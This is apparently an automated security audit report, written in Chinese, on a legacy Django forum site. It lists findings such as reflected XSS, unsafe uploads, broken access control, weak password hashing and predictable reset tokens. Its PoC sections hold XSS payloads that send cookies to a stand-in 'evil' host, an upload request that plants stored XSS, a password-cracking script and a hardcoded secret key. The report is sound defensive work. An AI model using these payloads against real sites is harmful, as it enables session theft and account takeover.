GET /ydata/attachment/1/download/
```
app/ydata/views.py:117-127 只调 get_object_or_404(Attachment,pk=id) 后 `f = open(a.get_absolute_path()); response = HttpResponse(f.read())`，无任何装饰器。该 URL 被工具的状态变更保护规则拦截（因 a.dtimes+=1 会写库），未实际请求；但状态变更保护规则本身也确认它会改数据库，侧面印证端点存在。
4) /ymedia/ 目录索引（已执行）：GET /ymedia/ → 200，`Index of /` 列出 bbs/ themes/ images/ js/ 1g1gasset/ ydata/。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 实测（目录索引 + 正文文件直读）+ 代码审查（ydata/views.py 装饰器对比））

实测：GET /ymedia/ → 200 `Index of /`；GET /ymedia/ydata/ → 200 `Index of ydata/`；GET /ymedia/ydata/topics/ → 200 `Index of ydata/topics/`，列出 1.src/1.html…；GET /ymedia/ydata/topics/1.src → 200，content-type: application/x-wais-source，响应体 `<script>document.title='TOPICXSS'</script>`。代码侧确认 app/ydata/views.py:101 show_attachment 与 :117 download_attachment 无任何 @login_required（而上行 :31 upload_single_file、:109 remove_attachment 均有）。/ydata/attachment/<id>/download/ 因会写库（a.dtimes+=1）被工具保护规则拦截，未实际请求。

![http_probe 文本证据：/ymedia/ydata/topics/ 目录索引页与 1.src 正文原文（工具集无浏览器截图能力，以探测器原文代替）](evidence/http_probe_ymedia_topics_dirlist.txt)

验证记录: `http_probe 证据日志：/ymedia/ -> 200 (Index of /)、/ymedia/ydata/ -> 200、/ymedia/ydata/topics/ -> 200 (Index of ydata/topics/ 列出 1.src..20.html)、/ymedia/ydata/topics/1.src -> 200 正文源码`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-013 · 目录级访问控制 has_access() 仅在写路径调用，阅读路径全部绕过受限目录隔离 `[high]`

- 类别: `access_control` · CWE: `CWE-284` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需要存在至少一个绑定了 groups 的 Catalog（需运维在后台配置；代码层默认全空，若未配置则影响面为零）

**问题描述**

目录/数据隔离缺失（ASVS V4.2.2）：ydata.models.Catalog.has_access(user) 是唯一的组级访问控制点（Catalog.groups 为空时所有人可访问，否则需在组），但它只在写路径被调用（wiki.add_post:141、ajax_add_topic:172、add_topic:192、replayAJAX:423）。所有读路径都不调用：wiki.topic:81-103、wiki.catalog:52-79、wiki.ajax_show_catalog:347-365、bbs.catalog:31-42、bbs.topic:44-56、bbs.catalog_forum:77-88。叠加 /ymedia/ydata/topics/ 目录可浏览（show_indexes=True），受限目录的正文实体直接可读。

- **输入来源 (source)**: URL 中的 topic/catalog id 与 /ymedia/ydata/topics/<id>.src 静态路径
- **危险点 (sink)**: app/wiki/views.py:81 topic() 与 :51 catalog()、app/bbs/views.py:30,44（均无 has_access 调用）
- **影响 (impact)**: 被 Catalog.groups 限制为“仅组内用户可访问”的目录，其主题列表与正文依然可被任何匿名用户直接读取（改 id，或用 /ymedia/ydata/topics/ 目录索引），访问控制形同虚设。
- **修复建议**: 将所有读视图（wiki.topic/catalog/ajax_show_catalog/ajax_show_posts、bbs.views 全部）统一加上 `if not topic.catalog.has_access(request.user): return HttpResponseForbidden(...)`；将 has_access 封装为可复用装饰器/中间件；同时禁止目录列表与正文目录直读。

**代码证据**

`app/wiki/views.py:81`

```python
@render_to('wiki/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        url = reverse ('wiki:topic_not_exist', args=[id])
        return HttpResponseRedirect(url)

    parents = get_parents (Catalog, topic.catalog.id)
    edit_topic_perm = request.user.has_perm ('ydata.edit_topic')

    posts = Post.objects.filter(topic=id, parent=None).order_by('created')
```

`app/wiki/views.py:140`

```python
    topic = get_object_or_404(Topic,pk=id)
    if not topic.catalog.has_access(request.user):
        return HttpResponseForbidden('<h1>您没有权限回复此帖！</h1>')
```

`app/ydata/models.py:91`

```python
    def has_access(self, user):
        ''' 判断用户是否有权限，如果一个 Catalog 还未指定用户组，所有用户都有权限 '''
        if self.groups.count() > 0:
            if user.is_authenticated():
                try:
                    self.groups.get(user__pk=user.id)
                except Group.DoesNotExist:
                    return False
            else:
                return False
        return True
```

`app/bbs/views.py:44`

```python
@render_to('bbs/topic.html')
def topic(request, id):

    try:
        topic = Topic.objects.get(pk=id)
    except Topic.DoesNotExist:
        url = reverse ('bbs:topic_not_exist', args=[id])
        return HttpResponseRedirect(url)

    parents = get_parents (Catalog, topic.catalog.id)
    posts = Post.objects.filter(topic=topic)

    return {'topic':topic, 'parents': parents, 'posts':posts}
```

**漏洞验证 PoC**

1) 代码对比：has_access() 只出现在写路径（app/wiki/views.py:141、:172、:192、:423），读路径 app/wiki/views.py:81-103 topic()、:51-79 catalog()、:346-365 ajax_show_catalog()、app/bbs/views.py:30 catalog()、:44 topic()、:76 catalog_forum() 均无 has_access 调用，也无需登录。
2) 复现（假设 Catalog 1 已绑定 groups，仅组内用户可见）：
```
GET /wiki/catalog/1/ HTTP/1.1        → 200，列出该目录所有 Topic
GET /wiki/topic/<id>/ HTTP/1.1       → 200，渲染受限主题与回复
GET /bbs/topic/<id>/ HTTP/1.1        → 200，同样绕过
GET /ymedia/ydata/topics/<id>.src    → 200，正文原文
```
3) 实测佐证：GET /ymedia/ydata/topics/ 返回 200 并列出全部 `1.src..20.src`；GET /ymedia/ydata/topics/1.src 返回 200 与主题正文原文（无需登录）。

**验证效果**（⚠️ 部分验证，方法: 代码审查（search has_access 定位调用点 + read_file 各读视图）+ http_probe 实测静态路径直读正文）

search 确认 has_access 在全项目仅被写路径视图调用（wiki/views.py:141、172、192、423）；read_file 确认 wiki.topic/catalog/ajax_show_catalog 与 bbs.catalog/topic/catalog_forum 全部无 has_access 调用且无 @login_required。运行侧实测：GET /ymedia/ydata/topics/ → HTTP 200 `Index of ydata/topics/`（列出 1.src..20.html）；GET /ymedia/ydata/topics/1.src → HTTP 200，content-type: application/x-wais-source，响应体 `<script>document.title='TOPICXSS'</script>`（匿名可读主题正文原文）。未能在运行侧构造绑定 groups 的受限目录（仓库无 fixtures，且需写操作）。

![http_probe 文本证据：匿名 GET /ymedia/ydata/topics/ 目录索引与 1.src 正文原文（工具集无浏览器截图能力）](evidence/http_probe_topics_index_bypass.txt)

验证记录: `http_probe 证据：/ymedia/ydata/topics/ -> 200 目录索引；/ymedia/ydata/topics/1.src -> 200 正文原文`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-014 · 附件上传：文件名未消毒、无类型限制、上传目录与静态资源同源且可列目录（/lab/uploadsf 还无认证） `[high]`

- 类别: `file_handling` · CWE: `CWE-434` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需一个登录账户（/ydata/uploadsf/<id>/）；/lab/uploadsf 无需登录

**问题描述**

文件上传控制不足（ASVS V4.4.1）：(1) app/ydata/views.py:78 把用户文件名直接拼接为落盘名 `local_name = str(id) + '-' + str(req.user.id) + '-' + f.name`，未调 os.path.basename 或任何白名单，随后 :79-84 `save_path = os.path.join(MEDIA_ROOT, ATTACHMENT_UPLOAD_TO, local_name)` 并 `open(save_path,'wb+')`（若客户端保留路径分隔符则存在目录穿越面）；(2) 无任何文件类型/扩展名限制（只限制 512KB 大小）；(3) settings.py:74-75 MEDIA_ROOT 与 MEDIA_URL='/ymedia/' 同源，上传目录 /ymedia/ydata/attachments/ 直接以静态资源方式对外（实测可列目录），上传的 .html/.svg 可被浏览器直接解析为 HTML 执行；(4) app/ylab/views.py:24-34 的上传视图甚至无需登录（接受 req.FILES.values()[0] 并回显文件名）。

- **输入来源 (source)**: multipart 上传的文件名（f.name）与文件内容
- **危险点 (sink)**: app/ydata/views.py:78-84 upload_single_file() 的 local_name 拼接与 open()；app/ylab/views.py:31-33 无认证上传与文件名注入 script
- **影响 (impact)**: 可在 /ymedia/ydata/attachments/ 下写入任意扩展名的文件（含 .html/.htm）并以同源 URL 对外，导致存储型 XSS 与钓鱼；文件名带路径分隔符时可能目录穿越写入任意可写路径（取决于 Django 1.2/1.3 是否已剥离上传文件名路径）；无认证的 /lab/uploadsf 可被匿名占满磁盘。
- **修复建议**: 上传文件名使用 uuid/secrets 生成并丢弃原始名（展示名单独入库并输出时转义）；用 os.path.basename + 白名单扩展名（并校验 content-type）；将上传目录移出静态服务路径（或禁止执行与目录列表），文件下载统一过带鉴权的视图；删除 /lab 上传视图。

**代码证据**

`app/ydata/views.py:77`

```python
    else:
        local_name = str(id) + '-' + str(req.user.id) + '-' + f.name
        save_path = os.path.join(settings.MEDIA_ROOT,
                                 ydata_settings.ATTACHMENT_UPLOAD_TO,
                                 local_name)
        save_file = open(save_path, 'wb+')
        for chunk in f.chunks():
            save_file.write(chunk)

        attachment = Attachment(user=req.user, name=f.name, path=local_name, size=f.size, hash=fhash)
```

`app/ydata/views.py:40`

```python
    f = req.FILES['single_file'] #req.FILES.values()[0]
    if f.size > ydata_settings.ATTACHMENT_SIZE_LIMIT:
        notes = u'文件太大： %s (限制大小： %s)' % (f.size, ydata_settings.ATTACHMENT_SIZE_LIMIT)
        r = u'<script type="text/javascript">window.parent.UploadError("%s");</script>' % notes
        return HttpResponse(r)
```

`app/ylab/views.py:24`

```python
def upload_single_file(req):
    ''' 仅仅处理上传的文件中的第一个 '''

    if req.method != 'POST':
        return HttpResponse("Just for POST test!")

    url = '/ydata/attachement/3'
    attachment = req.FILES.values()[0]
    innerHTML = u'<span><a href="%s">%s</a>， %s， <a href="%s/delete">删除</a></span>' % (url, attachment.name, attachment.size, url)
    r = u'<script type="text/javascript">window.parent.AfterSubmit(%s);</script>' % innerHTML
    return HttpResponse(r)
```

**漏洞验证 PoC**

1) 实测：上传目录以静态路径对外且可列目录：
```
GET /ymedia/ydata/attachments/ HTTP/1.1
```
→ HTTP 200，页面 `<h1>Index of ydata/attachments/</h1>`，直接列出所有已上传文件及其文件名（含随机数）。
2) 上传后可直接以同源 URL 访问：`/ymedia/ydata/attachments/<topicid>-<userid>-<原名>`。
3) 假设已登录，上传 .html 文件以制造存储型 XSS：
```
POST /ydata/uploadsf/1/ HTTP/1.1
Cookie: sessionid=<lowpriv>
Content-Type: multipart/form-data; boundary=---X

---X\r\nContent-Disposition: form-data; name="single_file"; filename="pwn.html"\r\nContent-Type: text/html\r\n\r\n<script>fetch('//evil/'+document.cookie)</script>\r\n---X--
```
→ 落盘路径 /ymedia/ydata/attachments/1-<uid>-pwn.html，向目标用户发送该 URL 即可在 ylinux.org 源下执行脚本。
4) /lab/uploadsf 无需登录即可上传任意文件（见 F-010）。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 实测（上传目录可列）+ 代码审查（ydata/views.py、ylab/views.py、settings.py 的 MEDIA_URL））

实测 GET /ymedia/ydata/attachments/ 返回 HTTP 200 且响应体为 `<h1>Index of ydata/attachments/</h1>` 列表（列出已上传文件名，证明上传目录以静态前缀对外且可枚举）；settings.py:74-75 确认 MEDIA_ROOT=PROJECT_ROOT+'/ymedia/' 与 MEDIA_URL='/ymedia/' 同源。代码侧确认 app/ydata/views.py:78 只做字符串拼接（无 basename/白名单），:41 仅校验大小，无扩展名/content-type 检查；app/ylab/views.py:24 无任何认证装饰器。因工具不允许 POST 上传，未实际执行上传。

![http_probe 文本证据：/ymedia/ydata/attachments/ 目录索引（上传文件可直接枚举与访问）](evidence/http_probe_attachments_dirlist.txt)

验证记录: `http_probe 证据日志：GET /ymedia/ydata/attachments/ -> 200 目录索引；GET /ymedia/ydata/topics/ -> 200 目录索引`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-015 · 高危运维接口（reboot/群发邮件/全表刷新）仅用普通内容域权限 delete_catalog 保护，且 GET 可触发 `[high]`

- 类别: `access_control` · CWE: `CWE-269` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需持有 ydata.delete_catalog 权限的账户（普通内容运营角色即可）

**问题描述**

功能级授权粒度不足（ASVS V4.1.1）：最危险的运维接口全部以“内容域的目录删除权限” ydata.delete_catalog 为门槛，无独立的高危权限或 is_superuser 要求：app/admin/views.py:358 reboot（os.popen('whoami') → os.system('killall -u %s' % user) 杀进程）、:374 email_to_all（遍历 User.objects.all() 给全体用户发信）、:410 update_bbs（遍历所有 Catalog/Topic 回写 last_topic/last_post）、:431 push_news（推送邮件）。代码注释自认“先随便选个高级点的权限”（:357、:409）。同时 del_user:250 用不存在的权限名 'just_admin_can_delete' 依赖 has_perm 短路（仅 superuser 能过）。四者均不校验 request.method。

- **输入来源 (source)**: 认证会话（按 permission_required('ydata.delete_catalog') 判定）与 URL /admin/reboot/
- **危险点 (sink)**: app/admin/views.py:358-365 reboot() 的 os.system('killall -u %s' % user)
- **影响 (impact)**: 持有一个普通目录删除权限的用户即可重启/杀进程导致服务中断、向全体用户群发邮件、全表数据重写，权限边界远超出其业务需求；叠加无 CSRF、无方法限制，纯 GET 即可完成。
- **修复建议**: 为 reboot/update_bbs/push_news/email_to_all 定义独立高危权限（如 ydata.system_maintenance）或直接要求 request.user.is_superuser；删除 os.system('killall -u %s' % user) 的写法，改由受控运维流程完成；所有运维端点改为 @require_POST + CSRF 保护并记审计日志。

**代码证据**

`app/admin/views.py:357`

```python
# 重启 fastcgi , 先随便选个高级点的权限
@permission_required('ydata.delete_catalog')
def reboot(request):

    import os
    user=os.popen('whoami').read().strip()
    os.system('killall -u %s' % user)

    return HttpResponseRedirect(reverse('home:index'))
```

`app/admin/views.py:374`

```python
@permission_required('ydata.delete_catalog')
def email_to_all(request):
    ''' 管理员群发邮件 '''


    if request.method == 'POST':
        form = ContactForm(request.POST)
        if form.is_valid():
            subject = form.cleaned_data['subject']
            message = form.cleaned_data['message']
            sender = form.cleaned_data['sender']

            recipients = []
```

`app/admin/views.py:409`

```python
# 更新 Catalog 和 Topic 的部分信息 , 先随便选个高级点的权限
@permission_required('ydata.delete_catalog')
def update_bbs(request):

    # [DEBUG] Update the newest topic
    for c in Catalog.objects.all():
        t = Topic.objects.filter(catalog = c).order_by('-updated')
        if t:
            c.last_topic = t[0]
            c.save()
```

`app/admin/views.py:248`

```python
# 这里用一个冒险的技巧，权限为'just_admin_can_delete'的
# 就可以删除用户，但是这只有 superuser 可以验证为 True 
@permission_required('just_admin_can_delete')
@render_to ('admin/del_user.html')
def del_user (request, id):

    user = get_object_or_404 (User, pk=id)
    # 这里等待以后验证是否已有其他关联
    user.delete()
    return HttpResponseRedirect(request.META.get('HTTP_REFERER', '/'))
```

**漏洞验证 PoC**

1) 权限门槛校验：app/admin/views.py:358、:374、:410、:431 四个视图全部标为 @permission_required('ydata.delete_catalog')，无任何 is_superuser / is_staff 判定，也无独立运维权限；代码注释自认“先随便选个高级点的权限”。
2) 触发方式（纯 GET，无 CSRF token，无方法限制）：
```
GET /admin/reboot/ HTTP/1.1
Cookie: sessionid=<持有 ydata.delete_catalog 的账户会话>
```
代码路径：permission_required 通过 → os.popen('whoami').read().strip() → os.system('killall -u <osuser>') → 当前用户所有进程（含 FastCGI）被杀。
3) 其他同门槛接口：GET /admin/update_bbs/（全表回写）、GET /admin/push_news/（群发）、POST /admin/user/email2all/（遍历 User.objects.all() 取齐邮箱后 loop send_mail）。
4) 叠加 CSRF（见 F-011）：管理员只要浏览到恶意页面就能被触发 /admin/reboot/。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file 通读 app/admin/views.py 与 urls.py））

已确认 app/admin/views.py:358 与 :410 均有 @permission_required('ydata.delete_catalog')（非 is_superuser），reboot 中 :362-363 为 `os.popen('whoami').read().strip()` + `os.system('killall -u %s' % user)`；email_to_all:390-396 遍历 User.objects.all() 发信；update_bbs:414-426 全表回写；四处均无 request.method 校验。未实际请求 /admin/reboot/（会杀掉服务进程，属破坏性操作，被工具保护规则拦截）。

![read_file 原文证据：reboot/email_to_all/update_bbs/push_news 均以 @permission_required('ydata.delete_catalog') 为门槛](evidence/admin_reboot_permission_code.txt)

验证记录: `代码证据：app/admin/views.py:357-365、:374、:409-427、:248-257；app/admin/urls.py:47-52`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-016 · 会话 Cookie 未加 HttpOnly、也未配置 Secure，XSS 可直接窃取会话 ID 接管账户 `[high]`

- 类别: `misconfiguration` · CWE: `CWE-922` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需站点存在一处 XSS（本仓库多处确认）且受害者已登录

**问题描述**

会话令牌保护不足（ASVS V3.4.3 / V7.1.1）：app/sessions/middleware.py:37-41 的 response.set_cookie(...) 未传 httponly（Django 1.2 的 set_cookie 本身没有该参数），且 settings.py 全文未设置 SESSION_COOKIE_HTTPONLY / SESSION_COOKIE_SECURE（`secure=settings.SESSION_COOKIE_SECURE or None` 在未配置时传 None，即不带 Secure）。叠加已实测的反射型 XSS（F-001）与 markup='none' 无 safe_mode 的存储型 XSS，会话 ID 可被 document.cookie 直接读走。

- **输入来源 (source)**: 任意注入到页面的 JS（反射型 XSS 已实测，存储型 XSS 静态确认）
- **危险点 (sink)**: app/sessions/middleware.py:37-41 set_cookie() 缺 httponly 参数；settings.py 未配置 SESSION_COOKIE_HTTPONLY
- **影响 (impact)**: XSS 可直接读走会话 ID 并重放，实现无需口令的账户接管；缺失 Secure 标志则明文 HTTP 下会话 Cookie 也可被同网段嗅探。叠加会话完整性仅为 md5(pickle+硬编码 SECRET_KEY)（CWE-321），风险更高。
- **修复建议**: 升级 Django 并在 set_cookie 传 httponly=True（或直接改用 django.contrib.sessions 中间件）；显式设置 SESSION_COOKIE_HTTPONLY=True、SESSION_COOKIE_SECURE=True 并全站 HTTPS；登录后重新生成 session_key；将 SECRET_KEY 改为环境变量注入。

**代码证据**

`app/sessions/middleware.py:37`

```python
                response.set_cookie(settings.SESSION_COOKIE_NAME,
                        request.session.session_key, max_age=max_age,
                        expires=expires, domain=settings.SESSION_COOKIE_DOMAIN,
                        path=settings.SESSION_COOKIE_PATH,
                        secure=settings.SESSION_COOKIE_SECURE or None)
```

`settings.py:79`

```python
SECRET_KEY = 'c#0cz^i$lyr6*b*xe-t@0tqc_c3dnju=+c1lk^k7(r^7lhz$g@'
```

`app/sessions/backends/base.py:86`

```python
    def encode(self, session_dict):
        "Returns the given session dictionary pickled and encoded as a string."
        pickled = pickle.dumps(session_dict, pickle.HIGHEST_PROTOCOL)
        pickled_md5 = md5_constructor(pickled + settings.SECRET_KEY).hexdigest()
        return base64.encodestring(pickled + pickled_md5)
```

**漏洞验证 PoC**

1) 代码路径：登录后（app/account/views.py:33 login(request, user)）请求进入 SessionMiddleware.process_response → :37-41 set_cookie(..., secure=settings.SESSION_COOKIE_SECURE or None)，**无 httponly 参数** → 响应头形如：
```
Set-Cookie: sessionid=<40位hex>; Path=/; expires=...
```
无 HttpOnly、无 Secure。
2) 叠合已实测的反射型 XSS（F-001）：
```
http://<target>/account/register/%3Cscript%3Efetch('//evil/'%2Bdocument.cookie)%3C/script%3E/
```
脚本在站点源下执行，能读到 sessionid 并外发（若带 HttpOnly 则 document.cookie 为空）。
3) 攻击者拿到 sessionid 后直接带着该 cookie 访问即可冒充受害者（无需口令）。
4) 静态搜索：settings.py 全文无 SESSION_COOKIE_HTTPONLY / SESSION_COOKIE_SECURE 配置项。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file 通读 app/sessions/middleware.py）+ http_probe 检查登录响应头）

read_file 确认 app/sessions/middleware.py:37-41 的 set_cookie 调用未传 httponly（Django 1.2 签名亦无此参），secure=settings.SESSION_COOKIE_SECURE or None 在 settings 未配置时为 None（无 Secure 标志）。http_probe 实测 GET /account/login/ 返回 HTTP 200、content-type: text/html，未观察到 Set-Cookie 头（该视图靠 set_test_cookie 在后续响应才写 Cookie）。未执行登录后比对响应头（工具不允许 POST 登录）。

验证记录: `代码证据：app/sessions/middleware.py:37-41；settings.py:79 与全文无 SESSION_COOKIE_HTTPONLY`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-001 · 注册/密码重置 URL 中的 key 未转义反射进 HTML（反射型 XSS） `[medium]`

- 类别: `xss` · CWE: `CWE-79` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 无，无需登录；需诱导受害者访问构造 URL

**问题描述**

注册完成视图与密码重置视图把 URL 路径中的 key 未经任何转义直接拼入 HttpResponseForbidden 的 HTML 响应体（ASVS V5.3.3 输出编码）。路由为 ^register/(?P<key>.+)/$ 与 ^password/reset/(?P<key>.+)/$（.+ 贪婪，可含 <>、引号），因此匿名访问者可用构造链接在站点源下执行任意 JavaScript；登录流程还会设置 testcookie 会话 Cookie，属于可被脚本读取的场景。

- **输入来源 (source)**: URL 路径参数 ?P<key>（app/account/urls.py:8 与 :13）
- **危险点 (sink)**: app/account/views.py:102 与 :208 的 HttpResponseForbidden('<h1>错误的 Key ： %s </h1>' % key)
- **影响 (impact)**: 反射型 XSS：在站点源下执行任意脚本，可窃取会话 Cookie/页面数据、伪造页面诱导操作，并可配合全站无 CSRF 防护的表单接口改动会话状态。
- **修复建议**: 不要手工拼 HTML，改用 render_to_response 的错误模板或对 key 调用 django.utils.html.escape；同时把 URL 正则收紧为 ^[a-f0-9]{40}$（与 SHA1_RE 一致）以从入口拒绝非法字符。

**代码证据**

`app/account/views.py:99`

```python
    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/views.py:205`

```python
    try:
        register = Register.objects.get(activation_key=key)
    except Register.DoesNotExist:
        return HttpResponseForbidden(u'<h1>错误的 Key ： %s </h1>' % key)
```

`app/account/urls.py:8`

```python
    url(r'^register/(?P<key>.+)/$', 'register', name='complete_register'),
```

**漏洞验证 PoC**

1) 只读 GET 请求（无需登录）：
```
GET /account/register/%3Cscript%3Ealert(document.cookie)%3C/script%3E/ HTTP/1.1
Host: <target>
```
2) 服务端返回 HTTP 403，响应体原样为：
```html
<h1>错误的 Key ： <script>alert(document.cookie)</script> </h1>
```
3) 密码重置端点同样可触发：
```
GET /account/password/reset/%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E/
```
返回 `<h1>错误的 Key ： <img src=x onerror=alert(1)> </h1>`
4) 预期效果：脚本在站点源下执行，可读取 document.cookie（含 testcookie）并外发。

**验证效果**（✅ 已验证，方法: http_probe 只读 GET 实际发送构造 URL 路径并比对响应体）

GET /account/register/%3Cscript%3Ealert(1)%3C/script%3E/ 返回 HTTP 403、content-type: text/html; charset=utf-8，响应体为 `<h1>错误的 Key ： <script>alert(1)</script> </h1>`；GET /account/password/reset/%3Cimg%20src=x%20onerror=alert(1)%3E/ 返回 HTTP 403，响应体为 `<h1>错误的 Key ： <img src=x onerror=alert(1)> </h1>`。payload 未被任何 HTML 转义。

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-002 · 密码存储使用单轮 SHA1 + 5 位弱盐（random.random），无任何慢哈希 `[medium]`

- 类别: `authentication` · CWE: `CWE-521` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需先获得口令哈希（数据库/备份泄露或 SQL 注入）；无其他前置条件

**问题描述**

自研密码存储（ASVS V2.4.1）固定使用单轮 SHA1：set_password 在 app/account/models.py:231 硬编码 algo='sha1'，:232 用 str(random.random()) 生成盐并截断为 5 个十六进制字符（约 20 bit），:233 计算 sha1(salt+raw_password)；check_password 在 :75-76 用普通 == 比较（非恒定时间，时序侧信道）。无 bcrypt/scrypt/argon2/PBKDF2 任何慢哈希或迭代；密码输入框也只限 max_length=32（RegisterForm，无复杂度/长度下限）。

- **输入来源 (source)**: 用户提交的明文口令（注册 RegisterForm、密码重置 SetPasswordForm、XML-RPC newPost 的 passwd 参数）
- **危险点 (sink)**: app/account/models.py:228-234 set_password() 与 :70-76 check_password()、:62-66 get_hexdigest()
- **影响 (impact)**: 口令库一旦泄露可被 GPU 快速离线破解（SHA1 单轮每秒数十亿次），还原用户明文口令；用户常跳站复用口令，导致账户接管与撞库。5 位盐也无法抵御预计算彩虹表。
- **修复建议**: 改用 hashlib.pbkdf2_hmac('sha256', raw, salt, 100000+) 或 bcrypt/argon2id；盐用 os.urandom(16) 且不截断；哈希比较改用 hmac.compare_digest；登录成功时对旧 sha1 格式做透明升级；补充密码长度/复杂度校验。

**代码证据**

`app/account/models.py:228`

```python
    def set_password(self, raw_password):
        "设置密码"
        import random
        algo = 'sha1'
        salt = get_hexdigest(algo, str(random.random()), str(random.random()))[:5]
        hsh = get_hexdigest(algo, salt, raw_password)
        self.password = '%s$%s$%s' % (algo, salt, hsh)
```

`app/account/models.py:62`

```python
    if algorithm == 'md5':
        return md5_constructor(salt + raw_password).hexdigest()
    elif algorithm == 'sha1':
        return sha_constructor(salt + raw_password).hexdigest()
    raise ValueError("未知加密算法")
```

`app/account/models.py:70`

```python
def check_password(raw_password, enc_password):
    """
    Returns a boolean of whether the raw_password was correct. Handles
    encryption formats behind the scenes.
    """
    algo, salt, hsh = enc_password.split('$')
    return hsh == get_hexdigest(algo, salt, raw_password)
```

`app/account/forms.py:227`

```python
class RegisterForm(forms.Form):
    username = forms.CharField(max_length=32)
    password_first = forms.CharField(max_length=32)
    password_second = forms.CharField(max_length=32)
```

**漏洞验证 PoC**

1) 代码路径（静态确认）：POST /account/register/<key>/ → RegisterManager.create_activate_user()（app/account/models.py:380 User.objects.create_user(username, email, password)）→ user.set_password() → 存储格式 `sha1$<5位盐>$<40位hex>`。
2) 数据库字段 `ylinux_user.password` 形如 `sha1$abcde$2fd4e1c67a2d28fced849ee1bb76e7391b93eb12`，验证方式仅为 sha1(salt+raw_password)。
3) 离线破解可复现脚本：
```python
import hashlib
enc = 'sha1$abcde$' + hashlib.sha1('abcde' + 'hunter2').hexdigest()
salt, h = enc.split('$')[1], enc.split('$')[2]
for cand in open('rockyou.txt'):
    cand = cand.strip()
    if hashlib.sha1(salt + cand).hexdigest() == h:
        print('cracked:', cand); break
```
4) 盐空间仅 16^5 = 1048576，单轮 SHA1 使普通口令在 GPU 上分钟级即可还原。

**验证效果**（⚠️ 部分验证，方法: 代码审查（read_file 通读 app/account/models.py 的 set_password/check_password/get_hexdigest）+ http_probe 确认登录/注册入口可达）

已确认 app/account/models.py:231 `algo = 'sha1'`、:232 盐由 get_hexdigest(algo, str(random.random()), str(random.random()))[:5] 截断至 5 字符、:233 单轮 sha1、:75-76 普通 `==` 比较。运行侧仅能确认入口可达：GET /account/login/ 返回 HTTP 200 且表单含 username/password 字段；未能在真实数据库上执行爆破（工具集无写操作权限、无 DB 访问，且仓库无 migrations/fixtures）。

验证记录: `http_probe 证据日志：GET /account/login/ -> 200（登录表单可达）`

**复核意见**（— 未复核）: 复核环节未覆盖该发现

---

### F-003 · 激活/密码重置密钥使用非安全 PRNG（random.random）+20 bit 盐派生 `[medium]`

- 类别: `crypto` · CWE: `CWE-338` · 置信度: `high`
- 复核: — 未复核
- 前置条件: 需目标邮箱已提交注册/重置申请（产生 Register 记录）；猜测命中后需请求 /account/register/<key>/ 或 /account/password/reset/<key>/

**问题描述**

注册激活密钥与密码重置密钥（Register.activation_key，ASVS V3.2.1）由 sha1(sha1(str(random.random()))[:5] + email) 生成。random.random 是 Mersenne Twister，非密码学安全 PRNG；盐被截断为 5 个十六进制字符（约 20 bit），且唯一其他输入 email 是公开可枚举的，因此令牌有效秘密空间仅约 2^20。

- **输入来源 (source)**: 邮箱地址（公开可枚举）+ 服务端 PRNG 输出（random.random）
- **危险点 (sink)**: app/account/models.py:364-369 RegisterManager.create_profile() 与 :427-430 Register.reset_activation_key()
- **影响 (impact)**: 可猜中/抢占他人邮箱的激活密钥，绕过邮箱所有权验证完成注册，或进入密码重置页（SetPasswordForm 无需旧密码）接管账户。
- **修复建议**: 改用 secrets.token_urlsafe(32) / os.urandom(32) 生成令牌；令牌使用完整高熵值并配合一次性与过期机制；不要用公开的 email 作为哈希输入的主要秘密。

**代码证据**

`app/account/models.py:361`

```python
    def create_profile(self, email):
        """ 创建一个 Email - Key 对 """

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(email, unicode):
            email = email.encode('utf-8')
        activation_key = sha_constructor(salt+email).hexdigest()
        return self.create(email=email,
                           activation_key=activation_key)
```

`app/account/models.py:424`

```python
    def reset_activation_key (self):
        ''' 重新生成 activation_key '''

        salt = sha_constructor(str(random.random())).hexdigest()[:5]
        if isinstance(self.email, unicode):
            email = self.email.encode('utf-8')
        self.activation_key = sha_constructor(salt+self.email).hexdigest()
```

`app/account/models.py:374`

```python
        if SHA1_RE.search(activation_key):
            try:
                profile = self.get(activation_key=activation_key)
            except self.model.DoesNotExist:
                return False
```

**漏洞验证 PoC**

1) 代码路径（静态确认）：POST /account/register/ 提交 victim@example.com → create_profile(email) → salt = sha1(str(random.random()))[:5]，activation_key = sha1(salt + email)。
2) 验证入口：GET /account/register/<key>/（正则 `.+`）→ Register.objects.get(activation_key=key)；命中则返回注册表单。
3) 实测枚举入口无限速：
```
GET /account/register/AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA/  → 403 <h1>错误的 Key ： ... </h1>
GET /account/register/<下一个候选>/   → 可无限重复
```
4) 令牌秘密仅为 5 位十六进制盐（16^5 = 1048576），且熵源为 Mersenne Twister；若同进程其他接口泄露随机数输出（另一用户的 salt），可进一步缩小候选空间。

**验证效果**（⚠️ 部分验证，方法: 代码审查 + http_probe 确认密钥校验入口存在且无速率限制）

代码确认 create_profile/reset_activation_key 均用 sha_constructor(str(random.random())).hexdigest()[:5] 作盐并 sha1 派生 key；运行侧实测 GET /account/register/ALREADY_ACTIVATED/ 与 GET /account/password/reset/ALREADY_ACTIVATED/ 均返回 HTTP 403 并回显 `<h1>错误的 Key ： ALREADY_ACTIVATED </h1>`，无速率限制/锁定/验证码，可反复枚举。未实际爆破成功（需先存在真实 Register 记录，且仅允许只读 GET）。

